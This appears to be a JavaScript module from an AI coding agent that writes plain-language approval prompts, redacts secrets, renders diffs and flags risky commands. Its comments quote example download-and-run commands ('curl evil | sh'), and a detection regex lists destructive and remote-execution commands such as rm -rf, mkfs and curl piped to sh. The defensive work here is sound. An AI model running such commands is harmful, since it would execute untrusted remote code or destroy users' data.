/**
 * Plain-language descriptions for actions that need user approval.
 *
 * This module deliberately has no terminal or browser dependencies so the CLI
 * and browser workspace can use the same wording. It redacts common credential
 * formats before text is shown in an approval card or copied into logs.
 */
import { redactSecretText } from './secret-shield.mjs';
import { showHiddenCharacters } from './untrusted-content.mjs';

export function redactApprovalSecrets(value) {
  return redactSecretText(String(value == null ? '' : value), { token: '[redacted secret]' })
    .replace(/\b(?:sk-ant-[A-Za-z0-9_-]{12,}|sk-proj-[A-Za-z0-9_-]{16,}|sk-[A-Za-z0-9_-]{16,}|AIza[A-Za-z0-9_-]{20,}|AQ\.[A-Za-z0-9_-]{30,}|gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|xox[abprs]-[A-Za-z0-9-]{10,}|AKIA[0-9A-Z]{16}|glpat-[A-Za-z0-9_-]{20,})\b/g, '[redacted secret]')
    .replace(/(\b(?:authorization|proxy-authorization)\s*[:=]\s*(?:bearer\s+)?)[^\s"'\x60,;]+/gi, '$1[redacted]')
    .replace(/(--?(?:api[_-]?key|access[_-]?token|refresh[_-]?token|password|passwd|secret|token|authorization|credential|private[_-]?key|client[_-]?secret)\s+)(?!(?:"|'?)\[redacted(?:\s+secret)?\](?:"|'?)(?=$|[\s,;]))(?:"[^"]*"|'[^']*'|[^\s,;]+)/gi, '$1[redacted]')
    .replace(/(\b(?:api[_ -]?key|access[_ -]?token|refresh[_ -]?token|password|passwd|secret|token|credential|private[_ -]?key|client[_ -]?secret)\b["']?\s*[:=]\s*["']?)(?!\[redacted(?:\s+secret)?\])[^"'\s,;]+/gi, '$1[redacted]');
}

// Long text keeps its start and its end. A cut at the end alone let a command
// hide its real work behind padding (`echo aaaa…; curl evil | sh`).
function headAndTail(text, limit) {
  const value = String(text || '');
  if (value.length <= limit) return value;
  const head = Math.ceil(limit * 0.6);
  const tail = limit - head;
  return value.slice(0, head) + '\n  … [' + (value.length - limit) + ' characters in the middle not shown] …\n  ' + value.slice(-tail);
}

function safeLabel(value, fallback = 'the requested item') {
  const text = redactApprovalSecrets(String(value == null ? '' : value).replace(/[\r\n\0]/g, ' ').trim()).slice(0, 500);
  return text ? '“' + text + '”' : fallback;
}

function inputValue(input, key) {
  return input && typeof input === 'object' && typeof input[key] === 'string' ? input[key] : '';
}

function diffBody(prefix, value) {
  const normalized = String(value == null ? '' : value).replace(/\r\n?/g, '\n');
  const lines = normalized.split('\n');
  if (lines.length > 1 && lines[lines.length - 1] === '') lines.pop();
  return lines.map((line) => prefix + line);
}

/**
 * A reviewable, redacted text diff for file-edit approvals. This is display
 * data only; it never changes the proposed input or how approval is enforced.
 */
export function formatApprovalDiff(toolName, input = {}) {
  const tool = String(toolName || '').toLowerCase();
  const path = redactApprovalSecrets(inputValue(input, 'path') || inputValue(input, 'notebook_path') || 'requested file');
  const chunks = [];
  const addChange = (oldText, newText, heading) => {
    chunks.push('--- a/' + path, '+++ b/' + path, '@@ ' + heading + ' @@');
    if (oldText !== undefined) chunks.push(...diffBody('-', redactApprovalSecrets(oldText)));
    if (newText !== undefined) chunks.push(...diffBody('+', redactApprovalSecrets(newText)));
  };

  if (tool === 'edit_file') {
    addChange(inputValue(input, 'old_string'), inputValue(input, 'new_string'), 'proposed replacement');
  } else if (tool === 'multi_edit' && Array.isArray(input.edits)) {
    input.edits.forEach((edit, index) => {
      if (edit && typeof edit === 'object') addChange(
        typeof edit.old_string === 'string' ? edit.old_string : '',
        typeof edit.new_string === 'string' ? edit.new_string : '',
        'change ' + (index + 1)
      );
    });
  } else if (tool === 'write_file') {
    chunks.push('--- /dev/null', '+++ b/' + path, '@@ proposed file contents @@');
    chunks.push(...diffBody('+', inputValue(input, 'content')));
  } else if (tool === 'notebook_edit' && typeof input.patch === 'string') {
    chunks.push(redactApprovalSecrets(input.patch));
  } else if (tool === 'apply_patch' && typeof input.patch === 'string') {
    chunks.push(redactApprovalSecrets(input.patch));
  }

  if (!chunks.length) return '';
  let output = redactApprovalSecrets(chunks.join('\n'));
  const max = 18000;
  if (output.length > max) output = output.slice(0, max) + '\n… [diff truncated for display]';
  return output;
}

// What the tool found out before asking, kept when a file, package or command prompt is reworded:
// the rehearsal's result (what the command would create, modify or delete), the reason
// a command is high risk, package-vetting warnings (likely typos of popular packages),
// apps it may disturb, where it runs (over SSH, in the OS sandbox, or without one), and
// protected-configuration warnings on edits and deletes. Indented continuation lines are flattened so the
// apps do not show them as code.
function keptNotes(original) {
  const lines = original.split(/\r?\n/);
  const out = [];
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i].trim();
    if (/^Rehearsal\b/.test(line)) {
      out.push(line);
      for (let j = i + 1; j < lines.length && /^\s{2,}\S/.test(lines[j]) && out.length < 12; j++, i++) {
        const body = lines[j].trim();
        out.push(body.charAt(0).toUpperCase() + body.slice(1));
      }
    } else if (/^(?:HIGH RISK:|Package check:|Warning: (?!this request contains)|It will run (?:on|inside|in) |This runs through a real shell)/.test(line)) out.push(line);
  }
  return out.length ? '\n' + headAndTail(out.join('\n'), 1500) : '';
}

export function formatApprovalMessage(prompt, meta = {}) {
  const original = redactApprovalSecrets(String(prompt == null ? '' : prompt).trim());
  const tool = String(meta && meta.tool || '').toLowerCase();
  const input = meta && meta.input && typeof meta.input === 'object' ? meta.input : {};
  const path = inputValue(input, 'path');
  const command = [inputValue(input, 'command'), ...(Array.isArray(input.args) ? input.args.filter((arg) => typeof arg === 'string').map((arg) => /^[\w@%+=:,./-]+$/.test(arg) ? arg : JSON.stringify(arg)) : [])].filter(Boolean).join(' ');
  let message = '';
  let risky = false;

  if (tool === 'exit_plan_mode') {
    // The whole plan: the user approves what they read, and it was cut at
    // 1,800 characters (the generic branch), hiding most steps of a real plan.
    message = redactApprovalSecrets(String(prompt == null ? '' : prompt).trim()).slice(0, 110_000) || 'The plan was not provided.';
  } else if (/^Allow (?:web_search to send this query to|fetch_url to retrieve public pages from) /.test(original)) {
    // "OASIS is asking permission to take this action: Allow web_search to..."
    // read as two questions and named the tool; the query was not shown.
    const search = original.startsWith('Allow web_search');
    const hosts = (original.match(/ (?:this query to|public pages from) (.+?) for the rest of this session\?/) || [])[1] || 'the web';
    const query = inputValue(input, 'query');
    const url = inputValue(input, 'url');
    message = search
      ? 'OASIS wants to search the web' + (query ? ' for:\n  ' + headAndTail(redactApprovalSecrets(query), 500) + '\n' : '. ') + 'The search goes to ' + hosts + '. Allowing covers searches for the rest of this session; opening a result page asks separately.'
      : 'OASIS wants to read web pages from ' + hosts + (url ? ':\n  ' + headAndTail(redactApprovalSecrets(url), 500) + '\n' : '. ') + 'Allowing covers that site for the rest of this session.';
  } else if (/^Call MCP server "[^"\n]+" tool "[^"\n]+" with arguments:\n/.test(original)) {
    // Only the JSON lines that happened to be indented showed as code, with
    // the braces as plain text around them. Indent the whole block.
    const [, server, toolName, body = ''] = original.match(/^Call MCP server "([^"\n]+)" tool "([^"\n]+)" with arguments:\n([\s\S]*?)(?:\nMCP tools can [^\n]*)?$/) || [];
    const json = headAndTail(body.trim(), 3000);
    const empty = !json || json === '{}';
    message = 'OASIS wants to use the ' + safeLabel(toolName) + ' tool from the ' + safeLabel(server) + ' MCP server' + (empty ? '.' : ' with:\n' + json.split('\n').map((line) => '  ' + line).join('\n')) +
      '\nMCP tools can read outside data or change other systems, depending on what this server allows.';
    risky = /\b(?:delete|remove|drop|destroy|uninstall|overwrite|wipe|purge|truncate)/i.test(toolName || '');
  } else if (/^Open an interactive terminal in the workspace\?\n/.test(original)) {
    // You opened the Terminal tab yourself: ask that directly, not "OASIS is
    // asking permission to take this action".
    message = 'Open a terminal in this project?\n' + original.split('\n').slice(1).map((line) => /^\s{2,}\S/.test(line) ? '  ' + line.trim().replace(/\s{2,}/g, ' ') : line.trim()).join('\n');
  } else if (tool === 'delete_file' || /^delete (?:the workspace )?file\b/i.test(original)) {
    const match = original.match(/^Delete the workspace file\s+(.+?)\?\s*/i);
    const target = path || (match && match[1]) || '';
    message = 'OASIS wants to delete the file ' + safeLabel(target) + '. A backup will be made first, but the file will be removed from your project. Approve only if that is what you intended.' + keptNotes(original);
    risky = true;
  } else if (tool === 'write_file' || tool === 'edit_file' || tool === 'multi_edit' || /^(?:write|edit|update|replace) (?:the )?(?:workspace )?file\b/i.test(original)) {
    const match = original.match(/^(?:write|edit|update|replace) (?:the )?(?:workspace )?file\s+(.+?)(?:\?|$)/i);
    const target = path || (match && match[1]) || '';
    const action = tool === 'write_file' ? 'create or replace' : 'change';
    message = 'OASIS wants to ' + action + ' the file ' + safeLabel(target) + '. Review the proposed change before approving it.' + keptNotes(original);
  } else if (tool === 'run_command' || tool === 'run_shell' || tool === 'powershell' || /^Run this command in the workspace\?/i.test(original)) {
    const match = original.match(/^Run this command in the workspace\?\s*\n\s*([^\n]+)/i);
    const commandText = command || (match && match[1].trim()) || '';
    message = 'OASIS wants to run this command in your project:\n  ' + (commandText ? headAndTail(redactApprovalSecrets(commandText), 4000).replace(/\n(?! {2})/g, '\n  ') : '[command details shown below]') +
      '\nCommands can change project files or run project scripts. Read the command before you approve it.' + keptNotes(original);
    risky = /\b(?:sudo|su\s+-|rm\s+-rf|mkfs(?:\.|\s)|diskpart|format\s+[a-z]:|shutdown|reboot|drop\s+(?:database|table)|chmod\s+-R\s+777|curl\b[^\n]*\|\s*(?:sh|bash))\b/i.test(commandText);
    if (/HIGH RISK:/i.test(original)) risky = true;
  } else if (/^Install package\s+/i.test(original)) {
    const match = original.match(/^Install package\s+(.+?)\s+using\s+(.+?)(?:\n|$)/i);
    message = 'OASIS wants to install package ' + safeLabel(match && match[1]) +
      (match && match[2] ? ' by running ' + safeLabel(match[2]) : '') +
      '. This changes your environment and may run third-party installer code. Approve only if you trust the package and source.' + keptNotes(original);
    risky = true;
  } else if (/^Install(?:\/update)? OASIS\b/i.test(original) || /^Install the reviewed OASIS plugin bundle\b/i.test(original)) {
    message = 'OASIS wants to install or update project software. This changes files or dependencies and may run code. Review the source and the requested action before approving it.';
    risky = true;
  } else {
    // Keep the prompt's lines: an MCP server summary, a plan or a terminal
    // command collapsed into one run-on sentence. Lines indented two or more
    // spaces stay indented (the apps show those as code).
    const normalized = redactApprovalSecrets(String(prompt == null ? '' : prompt).trim()).split(/\r?\n/).map((line) => {
      const body = line.trim().replace(/[ \t\f\v]+/g, ' ');
      return body && /^[ \t]{2,}\S/.test(line) ? '  ' + body : body;
    }).join('\n').replace(/\n{3,}/g, '\n\n');
    const clipped = headAndTail(normalized, 3000);
    message = 'OASIS is asking permission to take this action:\n' + (clipped || 'The action details were not provided.');
    risky = /\b(?:delete|remove|install|uninstall|overwrite|cannot be undone|high risk|format|drop database|sudo|rm\s+-rf|start the local.*gateway|detached background process|expose the local api)\b/i.test(original);
  }

  if (risky) message = 'WARNING — RISKY ACTION\n' + message;
  // Hidden and direction-changing characters are shown as <U+XXXX>, here too:
  // the command line above is rebuilt from the raw arguments.
  const shown = showHiddenCharacters(message);
  if (shown.count) { message = shown.text; risky = true; }
  if (/^Warning: this request contains \d+ hidden/.test(original)) risky = true;
  return { message, risky, diff: formatApprovalDiff(tool, input) };
}

// What a chat shows for an approval: the interactive prompt's wording, so
// secrets are redacted before they reach a third-party chat service and hidden
// characters are shown as <U+XXXX>. It fits one message (Discord allows 2,000
// characters) and keeps both ends: the risky part of a long command is often
// at the end ("... ; curl x | sh").
const CHAT_APPROVAL_CHARS = 1700;
export function chatApprovalText(message, meta = {}, max = CHAT_APPROVAL_CHARS) {
  const { message: text } = formatApprovalMessage(message, meta || {});
  if (text.length <= max) return text;
  const half = Math.floor((max - 40) / 2);
  return text.slice(0, half) + '\n[... ' + (text.length - 2 * half) + ' characters not shown ...]\n' + text.slice(-half);
}
